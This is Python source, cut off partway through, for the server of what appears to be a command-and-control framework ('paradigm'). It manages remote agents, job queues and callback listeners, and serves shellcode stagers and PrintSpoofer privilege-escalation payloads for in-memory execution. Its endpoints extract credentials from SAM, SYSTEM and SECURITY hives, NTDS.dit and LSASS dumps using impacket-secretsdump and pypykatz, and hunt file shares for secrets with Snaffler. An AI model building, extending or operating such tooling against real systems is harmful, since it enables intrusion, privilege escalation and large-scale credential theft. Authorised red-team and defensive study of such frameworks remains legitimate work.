#!/usr/bin/env python3
from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
from flask_cors import CORS
import base64
import fnmatch
import logging
import os
import shutil
import socket
import subprocess
import sys
import tempfile
from datetime import datetime, timezone
from uuid import uuid4
from collections import deque
from pathlib import Path

import json
import threading

from paradigm.server.auth import AuthManager
from paradigm.server.db import ParadigmDB
from paradigm.server.listeners import BaseListener, LISTENER_TYPES
from paradigm.server.stagers import STAGER_TYPES, LISTENER_STAGERS
from paradigm.utils import now

logging.getLogger("werkzeug").setLevel(logging.INFO)

from termcolor import colored

_DEFAULT_DIST_DIR = Path.home() / ".local" / "share" / "paradigm" / "dist"


_REPO_DIST_DIR = Path(__file__).resolve().parents[3] / "client" / "dist"


def _find_dist_dir(override: str | None = None) -> Path:
    """Locate the built frontend directory. Returns the path or calls sys.exit()."""
    if override:
        p = Path(override)
        if p.is_dir():
            return p
        print(colored(f"[ERR] dist dir not found: {p}. Run 'make install'.", "red"))
        sys.exit(1)
    # Check repo-relative client/dist/ first (dev), then user-wide install path
    if _REPO_DIST_DIR.is_dir():
        return _REPO_DIST_DIR
    if _DEFAULT_DIST_DIR.is_dir():
        return _DEFAULT_DIST_DIR
    print(colored(f"[ERR] dist dir not found: tried {_REPO_DIST_DIR} and {_DEFAULT_DIST_DIR}. Run 'make install'.", "red"))
    sys.exit(1)


class ParadigmServer:
    def __init__(self,
                 bind_ip: str,
                 bind_port: int,
                 tls: bool,
                 storage_dir: str,
                 dist_dir: str | None = None):
        self.bind_ip = bind_ip
        self.bind_port = bind_port
        self.tls = tls
        self.storage_dir = storage_dir
        self.dist_dir = _find_dist_dir(dist_dir)

        self.app = Flask(__name__, static_folder=None)
        self.app.config["MAX_CONTENT_LENGTH"] = 16 * 1024 * 1024
        CORS(self.app)
        self.socketio = SocketIO(self.app, cors_allowed_origins="*", async_mode="threading")

        # Database
        db_path = None
        if storage_dir:
            db_path = os.path.join(os.path.dirname(storage_dir), "paradigm.db")
        self.db = ParadigmDB(db_path)

        # Load persisted state
        self.jobs = self.db.load_jobs()
        self.results = self.db.load_results()
        # Demote in-flight jobs back to pending — the agent lost its
        # session on restart so these will never receive a result.
        for j in self.jobs.values():
            if j["status"] == "dispatched":
                j["status"] = "pending"
                j["dispatched_at"] = None
                self.db.save_job(j)
        self.queue = deque(
            jid for jid, j in self.jobs.items()
            if j["status"] == "pending"
        )
        # Purge old terminal jobs from DB and memory
        self.db.purge_old_jobs(keep=10000)
        terminal = [(jid, j) for jid, j in self.jobs.items()
                     if j["status"] in ("completed", "failed", "cancelled")]
        terminal.sort(key=lambda x: x[1].get("completed_at", ""), reverse=True)
        for jid, _ in terminal[10000:]:
            self.jobs.pop(jid, None)
            self.results.pop(jid, None)

        self.agents = {}  # agent_id -> agent record (transient)

        # Job lock — protects status check+write in cancel and dispatch
        self._job_lock = threading.Lock()

        # Listener registry
        self.listeners = {}  # listener_id -> Listener

        # Chat messages
        self.chat_messages = deque(self.db.load_chat(), maxlen=500)

        # Auth
        self.auth = AuthManager(self.db)
        if self.auth.seeded_password:
            from paradigm.main import _print_credentials_banner
            _print_credentials_banner(self.auth.seeded_password)

        self._register_routes()
        self._load_listeners()

    def _load_listeners(self):
        """Recreate listeners from saved config on startup."""
        configs = self.db.load_listeners()
        if not configs:
            return

        shared = dict(
            storage_dir=self.storage_dir,
            agents=self.agents,
            jobs=self.jobs,
            queue=self.queue,
            results=self.results,
            socketio=self.socketio,
            db=self.db,
            job_lock=self._job_lock,
        )
        for cfg in configs:
            lid = cfg["id"]
            listener_type = cfg.get("type", "http")
            cls = LISTENER_TYPES.get(listener_type)
            if cls is None:
                print(colored(f"[WARN] skipping listener {cfg.get('name', lid)} — unknown type '{listener_type}'", "yellow"))
                continue
            try:
                listener = cls.from_persist_dict(cfg, **shared)
            except (KeyError, ValueError) as e:
                print(colored(f"[WARN] skipping listener {cfg.get('name', lid)} — bad config: {e}", "yellow"))
                continue
            try:
                listener.start()
            except (Exception, SystemExit) as e:
                print(colored(f"[WARN] skipping listener {cfg.get('name', lid)}: {e}", "yellow"))
                continue
            self.listeners[lid] = listener
            info = listener.to_dict()
            self.socketio.emit("listener_new", info)
            print(colored("[LOAD]", "cyan"), f"Restored listener {cfg['name']}")

    @staticmethod
    def _check_port(host: str, port: int):
        """Fail fast if the port is already in use."""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            sock.bind((host, port))
        except OSError as e:
            print(colored(f"[ERR] cannot bind {host}:{port} — {e}", "red"))
            sys.exit(1)
        finally:
            sock.close()

    @staticmethod
    def _sd_notify_ready():
        """Send READY=1 to systemd if running under Type=notify."""
        addr = os.environ.get("NOTIFY_SOCKET")
        if not addr:
            return
        if addr[0] == "@":
            addr = "\0" + addr[1:]
        sock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        try:
            sock.connect(addr)
            sock.sendall(b"READY=1")
        finally:
            sock.close()

    def run(self):
        self._check_port(self.bind_ip, self.bind_port)
        self._sd_notify_ready()

        kwargs = dict(
            host=self.bind_ip,
            port=self.bind_port,
            use_reloader=False,
            log_output=True,
            allow_unsafe_werkzeug=True,
        )
        if self.tls:
            kwargs["ssl_context"] = "adhoc"

        print(f"Starting server on {self.bind_ip}:{self.bind_port}")
        self.socketio.run(self.app, **kwargs)

    @staticmethod
    def _effective_status(agent: dict) -> str:
        """Compute alive/dead/killed status for an agent."""
        status = agent.get("status", "alive")
        if status == "killed":
            return "killed"
        last_seen = agent.get("last_seen")
        if last_seen:
            try:
                dt = datetime.fromisoformat(last_seen.replace("Z", "+00:00"))
                if dt.tzinfo is None:
                    dt = dt.replace(tzinfo=timezone.utc)
                elapsed = (datetime.now(timezone.utc) - dt).total_seconds()
                sleep = agent.get("sleep", 2) or 2
                threshold = max(sleep * 3, 30)
                if elapsed > threshold:
                    return "dead"
            except (ValueError, TypeError):
                pass
        return "alive"

    def _agent_with_status(self, agent: dict) -> dict:
        """Return agent dict with computed effective status."""
        return {**agent, "status": self._effective_status(agent)}

    # --- routes ---
    def _register_routes(self):
        app = self.app

        # === AUTH MIDDLEWARE ===

        # API path prefixes that require authentication
        _API_PREFIXES = ("/agents", "/jobs", "/status", "/listeners", "/chat", "/secretsdump", "/lsassdump", "/ntdsdump", "/payloads", "/snaffler", "/scripts", "/privesc")

        @app.before_request
        def _auth_check():
            if request.method == "OPTIONS":
                return
            if request.path in ("/auth/login", "/auth/verify"):
                return
            # Only require auth for API routes, not static files
            if not any(request.path.startswith(p) for p in _API_PREFIXES):
                return
            header = request.headers.get("Authorization", "")
            if not header.startswith("Bearer "):
                return jsonify({"error": "authentication required"}), 401
            token = header[7:]
            username = self.auth.validate_token(token)
            if not username:
                return jsonify({"error": "invalid or expired token"}), 401
            request.operator = username

        # === AUTH ROUTES ===

        # Login rate limiting: per-IP tracking
        _login_attempts: dict[str, list[float]] = {}  # ip -> [timestamps]
        _login_lock = threading.Lock()
        _LOGIN_WINDOW = 60.0   # seconds
        _LOGIN_MAX = 5         # max attempts per window

        @app.route("/auth/login", methods=["POST"])
        def auth_login():
            import time
            client_ip = request.remote_addr or "unknown"
            now_ts = time.monotonic()

            # Clean old entries and check rate limit
            with _login_lock:
                attempts = _login_attempts.get(client_ip, [])
                attempts = [t for t in attempts if now_ts - t < _LOGIN_WINDOW]
                if len(attempts) >= _LOGIN_MAX:
                    _login_attempts[client_ip] = attempts
                    return jsonify({"error": "too many login attempts, try again later"}), 429

            data = request.get_json(silent=True) or {}
            username = data.get("username")
            password = data.get("password")
            if not username or not password:
                return jsonify({"error": "missing username or password"}), 400
            token = self.auth.authenticate(username, password)
            if not token:
                with _login_lock:
                    attempts = _login_attempts.get(client_ip, [])
                    attempts = [t for t in attempts if now_ts - t < _LOGIN_WINDOW]
                    attempts.append(now_ts)
                    _login_attempts[client_ip] = attempts
                return jsonify({"error": "invalid credentials"}), 401
            # Clear attempts on successful login
            with _login_lock:
                _login_attempts.pop(client_ip, None)
            return jsonify({"token": token, "username": username})

        @app.route("/auth/verify", methods=["GET"])
        def auth_verify():
            header = request.headers.get("Authorization", "")
            if not header.startswith("Bearer "):
                return jsonify({"valid": False})
            token = header[7:]
            username = self.auth.validate_token(token)
            if not username:
                return jsonify({"valid": False})
            return jsonify({"valid": True, "username": username})

        # === SOCKETIO AUTH ===

        @self.socketio.on("connect")
        def _socketio_auth_check(auth_data=None):
            from flask_socketio import disconnect as sio_disconnect
            if not auth_data or not isinstance(auth_data, dict):
                sio_disconnect()
                return
            token = auth_data.get("token")
            if not token or not self.auth.validate_token(token):
                sio_disconnect()
                return

        # === CONTROL API ===

        @app.route("/agents", methods=["GET"])
        def list_agents_api():
            """Return all registered agents as JSON."""
            return jsonify([self._agent_with_status(a) for a in list(self.agents.values())])

        @app.route("/agents/<agent_id>", methods=["GET"])
        def agent_info_api(agent_id):
            agent = self.agents.get(agent_id)
            if not agent:
                return jsonify({"error": "no such agent"}), 404
            return jsonify(self._agent_with_status(agent))

        @app.route("/agents/<agent_id>", methods=["DELETE"])
        def delete_agent_api(agent_id):
            if agent_id not in self.agents:
                return jsonify({"error": "no such agent"}), 404
            info = self.agents.pop(agent_id)
            jobs_to_cancel = []
            with self._job_lock:
                for jid, job in list(self.jobs.items()):
                    if job["agent_id"] == agent_id and job["status"] == "pending":
                        job["status"] = "cancelled"
                        job["completed_at"] = now()
                        try:
                            self.queue.remove(jid)
                        except ValueError:
                            pass
                        jobs_to_cancel.append(job)
            for job in jobs_to_cancel:
                self.db.save_job(job)
                self.socketio.emit("job_cancelled", job)
            print(colored("[DEL]", "red"),
                  f"Removed {info['username']}@{info['hostname']} pid={info.get('pid','?')} id={agent_id[:8]}")
            self.socketio.emit("agent_removed", info)
            return jsonify({"status": "deleted", "id": agent_id})

        @app.route("/jobs", methods=["POST"])
        def enqueue_job_api():
            data = request.get_json(silent=True) or {}
            agent_id = data.get("agent_id")
            cmd = data.get("op")
            if not agent_id or not cmd:
                return jsonify({"error": "missing agent_id or op"}), 400
            if agent_id not in self.agents:
                return jsonify({"error": "unknown agent"}), 404
            jid = self.enqueue(cmd, agent_id)
            job_data = {"id": jid, "op": cmd, "agent_id": agent_id}
            self.socketio.emit("job_queued", job_data)
            return jsonify(job_data)

        @app.route("/jobs/<jid>", methods=["GET"])
        def job_info_api(jid):
            job = self.jobs.get(jid)
            if not job:
                return jsonify({"error": "no such job"}), 404
            result = self.results.get(jid, {})
            return jsonify({**job, **result})

        @app.route("/jobs/<jid>", methods=["DELETE"])
        def cancel_job_api(jid):
            job = self.jobs.get(jid)
            if not job:
                return jsonify({"error": "no such job"}), 404
            with self._job_lock:
                if job["status"] != "pending":
                    return jsonify({"error": f"job is {job['status']}, only pending jobs can be cancelled"}), 409
                job["status"] = "cancelled"
                job["completed_at"] = now()
                try:
                    self.queue.remove(jid)
                except ValueError:
                    pass
            self.db.save_job(job)
            self.socketio.emit("job_cancelled", job)
            return jsonify({"status": "cancelled", "id": jid})

        @app.route("/status", methods=["GET"])
        def status_api():
            """Return summary of job queue and agent counts."""
            jobs_values = list(self.jobs.values())
            from importlib.metadata import version as pkg_version
            try:
                ver = pkg_version("paradigm")
            except Exception:
                ver = "unknown"
            return jsonify({
                "version": ver,
                "agents": len(self.agents),
                "queue": len(self.queue),
                "jobs_total": len(jobs_values),
                "pending": sum(1 for j in jobs_values if j["status"] == "pending"),
                "dispatched": sum(1 for j in jobs_values if j["status"] == "dispatched"),
                "completed": sum(1 for j in jobs_values if j["status"] == "completed"),
                "failed": sum(1 for j in jobs_values if j["status"] == "failed"),
                "cancelled": sum(1 for j in jobs_values if j["status"] == "cancelled"),
                "listeners": len(self.listeners),
            })

        @app.route("/status/interfaces", methods=["GET"])
        def interfaces_api():
            """Return IP addresses assigned to this machine."""
            import psutil
            addrs = ["0.0.0.0"]
            for iface, snics in psutil.net_if_addrs().items():
                for snic in snics:
                    if snic.family == socket.AF_INET and snic.address not in addrs:
                        addrs.append(snic.address)
            return jsonify(addrs)

        # === LISTENER MANAGEMENT ===

        @app.route("/listeners/types", methods=["GET"])
        def listener_types_api():
            """Return available listener types."""
            return jsonify(list(LISTENER_TYPES.keys()))

        @app.route("/listeners", methods=["POST"])
        def create_listener_api():
            data = request.get_json(silent=True) or {}

            listener_type = data.get("type", "http")
            cls = LISTENER_TYPES.get(listener_type)
            if cls is None:
                return jsonify({"error": f"unknown listener type '{listener_type}'"}), 400

            lid = str(uuid4())
            try:
                listener = cls.from_request(
                    data, lid,
                    storage_dir=self.storage_dir,
                    agents=self.agents,
                    jobs=self.jobs,
                    queue=self.queue,
                    results=self.results,
                    socketio=self.socketio,
                    db=self.db,
                    job_lock=self._job_lock,
                )
            except ValueError as e:
                return jsonify({"error": str(e)}), 400
            try:
                listener.start()
            except SystemExit:
                return jsonify({"error": "port is already in use"}), 409
            except Exception as e:
                return jsonify({"error": f"listener failed to start: {e}"}), 500
            self.listeners[lid] = listener
            info = listener.to_dict()
            self.socketio.emit("listener_new", info)
            persist = listener.to_persist_dict()
            self.db.save_listener(lid, persist["name"], persist["type"], persist)
            return jsonify(info)

        @app.route("/listeners", methods=["GET"])
        def list_listeners_api():
            return jsonify([l.to_dict() for l in list(self.listeners.values())])

        @app.route("/listeners/<lid>", methods=["DELETE"])
        def delete_listener_api(lid):
            listener = self.listeners.get(lid)
            if not listener:
                return jsonify({"error": "no such listener"}), 404
            info = listener.to_dict()
            listener.stop()
            self.listeners.pop(lid)
            self.socketio.emit("listener_removed", info)
            self.db.delete_listener(lid)
            return jsonify({"status": "deleted", "id": lid})

        # === STAGER ===

        @app.route("/listeners/<lid>/stager", methods=["GET"])
        def stager_api(lid):
            listener = self.listeners.get(lid)
            if not listener:
                return jsonify({"error": "no such listener"}), 404
            stager_names = LISTENER_STAGERS.get(listener.listener_type)
            if not stager_names:
                return jsonify({"error": f"no stagers for '{listener.listener_type}' listeners"}), 400
            stager_type = request.args.get("type", stager_names[0])
            if stager_type not in stager_names:
                return jsonify({"error": f"stager '{stager_type}' not available for '{listener.listener_type}' listeners"}), 400
            stager_entry = STAGER_TYPES.get(stager_type)
            if not stager_entry:
                return jsonify({"error": f"stager '{stager_type}' not found"}), 500
            compute_fn = stager_entry["compute_oneliners"]
            info = listener.to_dict()
            stager = compute_fn(info)
            return jsonify(stager)

        @app.route("/listeners/<lid>/stager/raw", methods=["GET"])
        def stager_raw_api(lid):
            """Return raw shellcode bytes as a binary download."""
            from flask import Response as FlaskResponse
            listener = self.listeners.get(lid)
            if not listener:
                return jsonify({"error": "no such listener"}), 404
            stager_names = LISTENER_STAGERS.get(listener.listener_type, [])
            stager_type = request.args.get("type", "shellcode")
            if stager_type not in stager_names:
                return jsonify({"error": f"stager '{stager_type}' not available"}), 400
            stager_entry = STAGER_TYPES.get(stager_type)
            if not stager_entry:
                return jsonify({"error": f"stager '{stager_type}' not found"}), 500
            compute_fn = stager_entry["compute_oneliners"]
            info = listener.to_dict()
            result = compute_fn(info)
            b64 = result.get("shellcode_base64")
            if b64:
                import base64 as b64mod
                raw = b64mod.b64decode(b64)
            elif stager_entry.get("get_stager"):
                # Native binary types (e.g. native_linux) — use get_stager directly
                raw = stager_entry["get_stager"](
                    agent_ip=info.get("callback_host", "127.0.0.1"),
                    agent_port=info.get("callback_port", 80),
                )
            else:
                return jsonify({"error": "no binary output for this stager type"}), 400
            return FlaskResponse(
                raw,
                mimetype="application/octet-stream",
                headers={"Content-Disposition": f'attachment; filename="paradigm_{stager_type}.bin"'},
            )

        # === PAYLOADS ===

        @app.route("/payloads/types", methods=["GET"])
        def payload_types_api():
            """Return payload type metadata grouped by listener type."""
            result = {}
            for listener_type, stager_names in LISTENER_STAGERS.items():
                entries = []
                for name in stager_names:
                    entry = STAGER_TYPES.get(name)
                    if entry:
                        entries.append({
                            "name": name,
                            "label": entry["label"],
                            "platform": entry["platform"],
                            "description": entry["description"],
                        })
                result[listener_type] = entries
            return jsonify(result)

        # === CHAT ===

        @app.route("/chat", methods=["GET"])
        def list_chat_api():
            return jsonify(list(self.chat_messages))

        @app.route("/chat", methods=["POST"])
        def send_chat_api():
            data = request.get_json(silent=True) or {}
            message = data.get("message", "").strip()
            if not message:
                return jsonify({"error": "missing message"}), 400
            msg = {
                "id": str(uuid4()),
                "username": request.operator,
                "message": message,
                "timestamp": now(),
            }
            self.chat_messages.append(msg)
            self.db.save_chat(msg)
            self.db.trim_chat()
            self.socketio.emit("chat_message", msg)
            return jsonify(msg)

        # === SCRIPTS ===

        _scripts_dir = Path(__file__).resolve().parent / "scripts"

        @app.route("/scripts", methods=["GET"])
        def list_scripts():
            scripts = []
            if _scripts_dir.is_dir():
                for f in sorted(_scripts_dir.iterdir()):
                    if f.is_file() and f.suffix.lower() == ".ps1":
                        scripts.append({"name": f.name, "size": f.stat().st_size})
            return jsonify(scripts)

        @app.route("/scripts", methods=["POST"])
        def upload_script():
            if "file" not in request.files:
                return jsonify({"error": "no file part"}), 400
            f = request.files["file"]
            if not f.filename or not f.filename.lower().endswith(".ps1"):
                return jsonify({"error": "only .ps1 files allowed"}), 400
            safe_name = os.path.basename(f.filename)
            if not safe_name or not safe_name.lower().endswith(".ps1"):
                return jsonify({"error": "invalid filename"}), 400
            _scripts_dir.mkdir(parents=True, exist_ok=True)
            dest = _scripts_dir / safe_name
            f.save(str(dest))
            return jsonify({"name": safe_name, "size": dest.stat().st_size})

        @app.route("/scripts/<name>", methods=["DELETE"])
        def delete_script(name):
            safe_name = os.path.basename(name)
            target = (_scripts_dir / safe_name).resolve()
            if not str(target).startswith(str(_scripts_dir.resolve()) + os.sep):
                return jsonify({"error": "invalid path"}), 400
            if not target.is_file():
                return jsonify({"error": "not found"}), 404
            target.unlink()
            return jsonify({"status": "deleted", "name": safe_name})

        # === PRIVESC: PrintSpoofer scripts ===

        _PRINTSPOOFER_DIR = Path(os.environ.get("PARADIGM_PRINTSPOOFER_DIR", os.path.expanduser("~/tools/sharp-printspoofer/dist")))

        @app.route("/privesc/printspoofer", methods=["GET"])
        def privesc_printspoofer():
            """Return the PrintSpoofer PS1 loader scripts as JSON text for IEX injection."""
            files = {}
            for name in ("Invoke-PrintSpooferLocal.ps1", "Invoke-SpoolSample.ps1"):
                fpath = _PRINTSPOOFER_DIR / name
                if not fpath.is_file():
                    return jsonify({"error": f"{name} not found — set PARADIGM_PRINTSPOOFER_DIR or run 'make install'"}), 404
                files[name] = fpath.read_text(encoding="utf-8")
            return jsonify(files)

        @app.route("/privesc/printspoofer/exe/<name>", methods=["GET"])
        def privesc_printspoofer_exe(name):
            """Serve PrintSpoofer EXE files for on-disk method."""
            allowed = {"PrintSpooferLocal.exe", "SpoolSample.exe"}
            if name not in allowed:
                return jsonify({"error": f"unknown file: {name}"}), 404
            fpath = _PRINTSPOOFER_DIR / name
            if not fpath.is_file():
                return jsonify({"error": f"{name} not found"}), 404
            return send_from_directory(str(_PRINTSPOOFER_DIR), name)

        # === SECRETS DUMP ===

        @app.route("/secretsdump", methods=["POST"])
        def secretsdump_api():
            # SYSTEM hive is 10-15 MB even on fresh installs; base64 + JSON pushes past 16 MB
            request.max_content_length = 100 * 1024 * 1024
            data = request.get_json(silent=True) or {}

            # Two modes: base64 inline (legacy) or filenames from storage_dir (upload mode)
            sam_file = data.get("sam_file")
            system_file = data.get("system_file")
            security_file = data.get("security_file")
            use_uploads = sam_file and system_file and security_file

            if not use_uploads:
                sam_b64 = data.get("sam")
                system_b64 = data.get("system")
                security_b64 = data.get("security")
                if not sam_b64 or not system_b64 or not security_b64:
                    return jsonify({"error": "missing sam, system, or security"}), 400

            tmpdir = tempfile.mkdtemp(prefix="paradigm-samdump-")
            uploaded_paths: list[str] = []
            try:
                sam_path = os.path.join(tmpdir, "SAM")
                system_path = os.path.join(tmpdir, "SYSTEM")
                security_path = os.path.join(tmpdir, "SECURITY")

                if use_uploads:
                    # Read hive files from storage_dir
                    for fname, dest in [(sam_file, sam_path), (system_file, system_path), (security_file, security_path)]:
                        safe = os.path.basename(fname)
                        src = os.path.join(self.storage_dir, safe)
                        if not os.path.isfile(src):
                            return jsonify({"error": f"uploaded file not found: {safe}"}), 404
                        uploaded_paths.append(src)
                        try:
                            shutil.copy2(src, dest)
                        except OSError as e:
                            return jsonify({"error": f"failed to copy hive file {safe}: {e}"}), 500
                else:
                    # Decode base64 hive data to temp files
                    try:
                        with open(sam_path, "wb") as f:
                            f.write(base64.b64decode(sam_b64, validate=True))
                        with open(system_path, "wb") as f:
                            f.write(base64.b64decode(system_b64, validate=True))
                        with open(security_path, "wb") as f:
                            f.write(base64.b64decode(security_b64, validate=True))
                    except Exception as e:
                        return jsonify({"error": f"invalid base64 data: {e}"}), 400

                # Run impacket-secretsdump
                try:
                    result = subprocess.run(
                        [
                            "impacket-secretsdump",
                            "-sam", sam_path,
                            "-system", system_path,
                            "-security", security_path,
                            "LOCAL",
                        ],
                        stdout=subprocess.PIPE,
                        stderr=subprocess.STDOUT,
                        text=True,
                        timeout=30,
                    )
                except FileNotFoundError:
                    return jsonify({"error": "impacket-secretsdump not found — install impacket (pip install impacket)"}), 500
                except subprocess.TimeoutExpired:
                    return jsonify({"error": "secretsdump timed out after 30s"}), 500

                output = result.stdout
                if result.returncode != 0 and not output:
                    output = "secretsdump failed with no output"

                return jsonify({"output": output})
            finally:
                shutil.rmtree(tmpdir, ignore_errors=True)
                # Clean up uploaded hive files from storage_dir
                for p in uploaded_paths:
                    try:
                        os.remove(p)
                    except OSError:
                        pass

        # === LSASS DUMP ===

        @app.route("/lsassdump", methods=["POST"])
        def lsassdump_api():
            request.max_content_length = 500 * 1024 * 1024
            data = request.get_json(silent=True) or {}

            # Two modes: uploaded filename from storage_dir, or base64 inline
            dump_file = data.get("dump_file")
            dump_b64 = data.get("dump")
            use_upload = bool(dump_file)

            if not use_upload and not dump_b64:
                return jsonify({"error": "missing dump or dump_file"}), 400

            import gzip as _gzip

            uploaded_path: str | None = None
            tmpdir = tempfile.mkdtemp(prefix="paradigm-lsassdump-")
            try:
                if use_upload:
                    safe = os.path.basename(dump_file)
                    src = os.path.join(self.storage_dir, safe)
                    if not os.path.isfile(src):
                        return jsonify({"error": f"uploaded file not found: {safe}"}), 404
                    uploaded_path = src
                    # Decompress if gzipped
                    if safe.endswith(".gz"):
                        dump_path = os.path.join(tmpdir, "lsass.dmp")
                        try:
                            with _gzip.open(src, "rb") as gz_in, open(dump_path, "wb") as f_out:
                                shutil.copyfileobj(gz_in, f_out)
                        except (_gzip.BadGzipFile, EOFError, OSError) as e:
                            return jsonify({"error": f"gzip decompression failed (corrupt or not gzipped): {e}"}), 400
                    else:
                        dump_path = src
                else:
                    dump_path = os.path.join(tmpdir, "lsass.dmp")
                    try:
                        with open(dump_path, "wb") as f:
                            f.write(base64.b64decode(dump_b64, validate=True))
                    except Exception as e:
                        return jsonify({"error": f"invalid base64 data: {e}"}), 400

                try:
                    result = subprocess.run(
                        ["pypykatz", "lsa", "minidump", "--json", dump_path],
                        stdout=subprocess.PIPE,
                        stderr=subprocess.PIPE,
                        text=True,
                        timeout=120,
                    )
                except FileNotFoundError:
                    return jsonify({"error": "pypykatz not found — install pypykatz (pip install pypykatz)"}), 500
                except subprocess.TimeoutExpired:
                    return jsonify({"error": "pypykatz timed out after 120s"}), 500

                output = result.stdout.strip()
                if result.returncode != 0 and not output:
                    stderr = result.stderr.strip() if result.stderr else "unknown error"
                    return jsonify({"error": f"pypykatz failed: {stderr}"}), 500

                # pypykatz --json outputs JSON keyed by filename: { "lsass.dmp": { ... } }
                # Unwrap the filename key so frontend always gets { logon_sessions, ... }
                try:
                    parsed = json.loads(output)
                except json.JSONDecodeError:
                    return jsonify({"error": "pypykatz returned invalid JSON", "raw": output}), 500

                if isinstance(parsed, dict) and "logon_sessions" not in parsed:
                    for v in parsed.values():
                        if isinstance(v, dict) and "logon_sessions" in v:
                            parsed = v
                            break

                return jsonify(parsed)
            finally:
                shutil.rmtree(tmpdir, ignore_errors=True)
                if uploaded_path:
                    try:
                        os.remove(uploaded_path)
                    except OSError:
                        pass

        # === NTDS DUMP ===

        @app.route("/ntdsdump", methods=["POST"])
        def ntdsdump_api():
            import gzip as _gzip

            data = request.get_json(silent=True) or {}
            ntds_file = data.get("ntds_file")
            system_file = data.get("system_file")

            if not ntds_file or not system_file:
                return jsonify({"error": "missing ntds_file or system_file"}), 400

            uploaded_paths: list[str] = []
            tmpdir = tempfile.mkdtemp(prefix="paradigm-ntdsdump-")
            try:
                ntds_path = os.path.join(tmpdir, "ntds.dit")
                system_path = os.path.join(tmpdir, "SYSTEM")

                for fname, dest in [(ntds_file, ntds_path), (system_file, system_path)]:
                    safe = os.path.basename(fname)
                    src = os.path.join(self.storage_dir, safe)
                    if not os.path.isfile(src):
                        return jsonify({"error": f"uploaded file not found: {safe}"}), 404
                    uploaded_paths.append(src)
                    try:
                        if safe.endswith(".gz"):
                            with _gzip.open(src, "rb") as gz_in, open(dest, "wb") as f_out:
                                shutil.copyfileobj(gz_in, f_out)
                        else:
                            shutil.copy2(src, dest)
                    except (_gzip.BadGzipFile, EOFError):
                        return jsonify({"error": f"corrupt gzip file: {safe}"}), 400
                    except OSError as e:
                        return jsonify({"error": f"failed to copy {safe}: {e}"}), 500

                try:
                    result = subprocess.run(
                        [
                            "impacket-secretsdump",
                            "-ntds", ntds_path,
                            "-system", system_path,
                            "LOCAL",
                        ],
                        stdout=subprocess.PIPE,
                        stderr=subprocess.STDOUT,
                        text=True,
                        timeout=600,
                    )
                except FileNotFoundError:
                    return jsonify({"error": "impacket-secretsdump not found — install impacket"}), 500
                except subprocess.TimeoutExpired:
                    return jsonify({"error": "secretsdump timed out after 600s"}), 500

                output = result.stdout
                if result.returncode != 0 and not output:
                    output = "secretsdump failed with no output"

                return jsonify({"output": output})
            finally:
                shutil.rmtree(tmpdir, ignore_errors=True)
                for p in uploaded_paths:
                    try:
                        os.remove(p)
                    except OSError:
                        pass

        # === SNAFFLER ===

        def _normalize_win_path(p: str) -> str:
            """Replace backslashes so os.path.basename works on Linux."""
            return p.replace("\\", "/")

        def _parse_mtime(val) -> float:
            """Convert mtime to epoch float. Accepts epoch number or date string."""
            if isinstance(val, (int, float)):
                return float(val)
            if not val:
                return 0.0
            try:
                return float(val)
            except (ValueError, TypeError):
                pass
            # Try Windows date formats (e.g. "5/8/2021 8:12:06 AM")
            from datetime import datetime
            for fmt in ("%m/%d/%Y %I:%M:%S %p", "%Y-%m-%d %H:%M:%S",
                        "%m/%d/%Y %H:%M:%S"):
                try:
                    return datetime.strptime(str(val), fmt).timestamp()
                except ValueError:
                    continue
            return 0.0

        def _file_result_to_dict(fr, path, size):
            """Convert a snaffler FileResult to a JSON-serialisable dict."""
            return {
                "path": path,
                "triage": fr.triage.name,
                "triage_level": fr.triage.value[1],
                "rule_name": fr.rule_name,
                "match": fr.match or "",
                "context": fr.context or "",
                "size": size,
            }

        def _sanitize_scan_id(scan_id):
            """Sanitize scan_id to prevent path traversal."""
            if not scan_id or not isinstance(scan_id, str):
                return None
            # Only allow alphanumeric, dash, underscore, colon, dot
            import re
            clean = re.sub(r"[^a-zA-Z0-9_:\-.]", "", scan_id)
            return clean if clean else None

        def _snaffler_log(scan_id, message):
            """Append a timestamped line to the scan log file."""
            safe_id = _sanitize_scan_id(scan_id)
            if not safe_id:
                return
            try:
                ts = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
                with open(f"/tmp/paradigm-snaffler-{safe_id}.log", "a") as f:
                    f.write(f"[{ts}] {message}\n")
            except Exception:
                pass

        def _snaffler_save_findings(scan_id, findings):
            """Append findings to the scan JSON file."""
            safe_id = _sanitize_scan_id(scan_id)
            if not safe_id or not findings:
                return
            try:
                path = f"/tmp/paradigm-snaffler-{safe_id}.json"
                existing = []
                if os.path.exists(path):
                    with open(path, "r") as f:
                        existing = json.load(f)
                existing.extend(findings)
                with open(path, "w") as f:
                    json.dump(existing, f, indent=2)
            except Exception:
                pass

        @app.route("/snaffler/check", methods=["POST"])
        def snaffler_check_api():
            try:
                from snaffler import Snaffler, FileCheckStatus
            except ImportError:
                return jsonify({"error": "snaffler-ng not found — install it (pip install snaffler-ng)"}), 500

            data = request.get_json(silent=True) or {}
            entries = data.get("entries")
            if not entries or not isinstance(entries, list):
                return jsonify({"error": "missing or invalid entries"}), 400

            scan_id = data.get("scan_id")
            options = data.get("options") or {}
            snaf_kwargs = {k: v for k, v in options.items() if k in ("min_interest", "max_read_bytes")}
            raw_exclude = options.get("exclude_unc") or []
            if not isinstance(raw_exclude, list):
                return jsonify({"error": "exclude_unc must be a list"}), 400
            exclude_globs = [_normalize_win_path(g).lower() for g in raw_exclude]
            snaf = Snaffler(**snaf_kwargs)

            _snaffler_log(scan_id, f"check: {len(entries)} files, options={options}")

            matched = []
            needs_content = []
            for entry in entries:
                path = entry.get("path", "")
                size = entry.get("size", 0) or 0
                mtime = _parse_mtime(entry.get("mtime", 0))
                if not path:
                    continue
                norm = _normalize_win_path(path)
                if exclude_globs and any(fnmatch.fnmatch(norm.lower(), g) for g in exclude_globs):
                    continue
                result = snaf.check_file(norm, size, mtime)
                if result.status == FileCheckStatus.SNAFFLE and result.result:
                    # check_file doesn't apply min_interest — filter here
                    filtered = snaf._apply_filters(result.result)
                    if filtered:
                        matched.append(_file_result_to_dict(filtered, path, size))
                elif result.status in (FileCheckStatus.NEEDS_CONTENT,
                                       FileCheckStatus.CHECK_KEYS,
                                       FileCheckStatus.PEEK_ARCHIVE):
                    needs_content.append({"path": path, "size": size, "mtime": mtime})

            _snaffler_log(scan_id, f"check result: {len(matched)} matched, {len(needs_content)} needs_content")
